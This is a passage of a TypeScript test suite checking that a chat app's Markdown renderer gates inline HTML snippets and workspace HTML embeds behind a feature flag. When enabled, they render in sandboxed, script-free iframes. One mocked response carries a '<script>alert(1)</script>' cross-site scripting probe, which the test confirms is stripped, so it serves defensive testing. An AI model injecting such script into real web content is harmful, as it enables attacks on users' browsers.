  it("gates fenced html-inline/html-snippet blocks and workspace .html/.htm embeds when chat.inline_html is off, while keeping inline workspace images enabled", async () => {
    const fetchCalls: string[] = [];
    const origFetch = globalThis.fetch;
    globalThis.fetch = (async (url: string | URL | Request) => {
      fetchCalls.push(String(url));
      return Response.json({ content: "<div>should not fetch</div>" });
    }) as typeof fetch;

    const openedPaths: string[] = [];
    const container = document.createElement("div");
    document.body.appendChild(container);
    const root = createRoot(container);

    const md = [
      "```html-inline height=320 title=\"Flow\"",
      "<div class=\"box\">Fenced inline HTML</div>",
      "```",
      "",
      "```html-snippet",
      "<p>Snippet variant</p>",
      "```",
      "",
      "![Flow Diagram](diagrams/flow.html)",
      "",
      "![Summary Card](/srv/acme/work/cards/summary.htm)",
      "",
      "![File URL Card](file:///srv/acme/work/diagrams/from-file.html)",
      "",
      "![Revenue Chart](charts/rev.png)",
      "",
      "![Arch SVG](file:///srv/acme/work/out/arch.svg)",
    ].join("\n");

    try {
      setFeatures([]);
      await act(async () => {
        root.render(
          React.createElement(
            WorkspaceFileLinksContext.Provider,
            { value: { ...CTX, onOpenFile: (relPath: string) => openedPaths.push(relPath) } },
            React.createElement(MarkdownContent, { content: md }),
          ),
        );
      });

      // No inline HTML snippets, no iframes, no loading placeholders, and ZERO ?read=1 fetches
      assert.equal(container.querySelectorAll("[data-inline-html-snippet]").length, 0);
      assert.equal(container.querySelectorAll("[data-inline-html-loading]").length, 0);
      assert.equal(container.querySelectorAll("iframe").length, 0);
      assert.deepEqual(fetchCalls, []);

      // Both fenced blocks fell back to standard fenced code blocks
      const codeBlocks = [...container.querySelectorAll("pre > code")].map((el) => el.textContent ?? "");
      assert.equal(codeBlocks.length, 2);
      assert.ok(codeBlocks[0].includes("<div class=\"box\">Fenced inline HTML</div>"));
      assert.ok(codeBlocks[1].includes("<p>Snippet variant</p>"));

      // Relative and absolute workspace .html/.htm embeds fell back to clickable WorkspaceFileInlineLink inside <p>
      const openFlow = container.querySelector('[data-workspace-file-open="diagrams/flow.html"]') as HTMLElement | null;
      assert.ok(openFlow, "expected clickable workspace file link for diagrams/flow.html");
      assert.equal(openFlow.textContent, "Flow Diagram");
      assert.ok(openFlow.closest("p"), "expected inline html fallback link to stay inside <p>");
      assert.ok(container.querySelector('[data-workspace-file-download="diagrams/flow.html"]'));

      const openHtm = container.querySelector('[data-workspace-file-open="cards/summary.htm"]') as HTMLElement | null;
      assert.ok(openHtm, "expected clickable workspace file link for cards/summary.htm");
      assert.equal(openHtm.textContent, "Summary Card");
      assert.ok(openHtm.closest("p"));

      // Clicking the fallback link invokes onOpenFile
      openFlow.click();
      assert.deepEqual(openedPaths, ["diagrams/flow.html"]);

      // file:// .html embed failed closed in workspaceMarkdownUrlTransform to non-iframe fallback inside <p>
      const blocked = container.querySelector('[data-inline-image-blocked="1"]') as HTMLElement | null;
      assert.ok(blocked, "expected graceful blocked fallback for file:// .html embed when flag is off");
      assert.ok(blocked.textContent?.includes("File URL Card"));
      assert.ok(blocked.closest("p"));

      // Workspace images STILL render inline with InlineChatImage regardless of chat.inline_html
      const imgs = [...container.querySelectorAll("img")];
      assert.equal(imgs.length, 2);
      assert.equal(imgs[0].getAttribute("src"), workspaceFileRawUrl(CTX.workspaceId, "charts/rev.png"));
      assert.equal(imgs[1].getAttribute("src"), workspaceFileRawUrl(CTX.workspaceId, "out/arch.svg"));
      assert.equal(imgs[0].closest("p"), null, "block image figure must not be nested inside <p>");
      assert.equal(imgs[1].closest("p"), null, "block image figure must not be nested inside <p>");
    } finally {
      await act(async () => {
        root.unmount();
      });
      container.remove();
      setFeatures([]);
      globalThis.fetch = origFetch;
    }
  });

  it("restores fenced html-inline/html-snippet blocks and workspace .html/.htm embeds when chat.inline_html is enabled", async () => {
    const fetchCalls: string[] = [];
    const origFetch = globalThis.fetch;
    globalThis.fetch = (async (url: string | URL | Request) => {
      const s = String(url);
      fetchCalls.push(s);
      return Response.json({ content: "<section><p>Loaded snippet</p><script>alert(1)</script></section>" });
    }) as typeof fetch;

    const container = document.createElement("div");
    document.body.appendChild(container);
    const root = createRoot(container);

    const oversized = "<div>" + "x".repeat(INLINE_HTML_MAX_BYTES + 16) + "</div>";
    const md = [
      "```html-inline height=320 title=\"Flow\"",
      "<div class=\"box\">Fenced inline HTML</div>",
      "```",
      "",
      "```html-snippet",
      "<p>Snippet variant</p>",
      "```",
      "",
      "```html-inline",
      oversized,
      "```",
      "",
      "![Flow Diagram](diagrams/flow.html)",
      "",
      "![File Card](file:///srv/acme/work/cards/summary.htm)",
      "",
      "![Revenue Chart](charts/rev.png)",
    ].join("\n");

    try {
      setFeatures([
        {
          id: "chat.inline_html",
          label: "Inline HTML snippets",
          stage: "experimental",
          default: false,
          enabled: true,
          override: true,
        },
      ]);

      await act(async () => {
        root.render(
          React.createElement(
            WorkspaceFileLinksContext.Provider,
            { value: { ...CTX, onOpenFile: () => {} } },
            React.createElement(MarkdownContent, { content: md }),
          ),
        );
      });
      // Flush resolved ?read=1 fetches
      await act(async () => {
        await Promise.resolve();
        await Promise.resolve();
      });

      // Both workspace .html/.htm embeds fetched via ?read=1
      assert.deepEqual(fetchCalls, [
        workspaceFileReadUrl(CTX.workspaceId, "diagrams/flow.html"),
        workspaceFileReadUrl(CTX.workspaceId, "cards/summary.htm"),
      ]);

      // 2 fenced snippets + 2 workspace file snippets = 4 sandboxed no-JS iframes
      const snippets = [...container.querySelectorAll('[data-inline-html-snippet="1"]')];
      assert.equal(snippets.length, 4);
      // Header UI omits "no JS" text and pill badges; untitled fenced snippet falls back to plain "HTML"
      for (const snippet of snippets) {
        assert.doesNotMatch(snippet.textContent ?? "", /no JS/i);
      }
      assert.equal(snippets[0].querySelector("span")?.textContent, "Flow");
      assert.equal(snippets[1].querySelector("span")?.textContent, "HTML");
      const iframes = [...container.querySelectorAll("iframe")];
      assert.equal(iframes.length, 4);
      for (const iframe of iframes) {
        assert.equal(iframe.getAttribute("sandbox"), "");
        assert.equal(iframe.getAttribute("referrerpolicy"), "no-referrer");
        assert.doesNotMatch(iframe.getAttribute("srcdoc") ?? "", /<script|alert\(1\)/i);
        assert.equal(iframe.closest("p"), null, "block HTML snippet must not be nested inside <p>");
      }

      // Workspace HTML embeds carry their workspace file attribute
      assert.ok(container.querySelector('[data-workspace-html-file="diagrams/flow.html"]'));
      assert.ok(container.querySelector('[data-workspace-html-file="cards/summary.htm"]'));

      // Oversized fenced html-inline (> 128 KB) still falls back to a plain code block
      const codeBlocks = [...container.querySelectorAll("pre > code")];
      assert.equal(codeBlocks.length, 1);

      // Inline workspace image still renders
      const imgs = [...container.querySelectorAll("img")];
      assert.equal(imgs.length, 1);
      assert.equal(imgs[0].getAttribute("src"), workspaceFileRawUrl(CTX.workspaceId, "charts/rev.png"));
    } finally {
      await act(async () => {
        root.unmount();
      });
      container.remove();
      setFeatures([]);
      globalThis.fetch = origFetch;
    }
  });
});
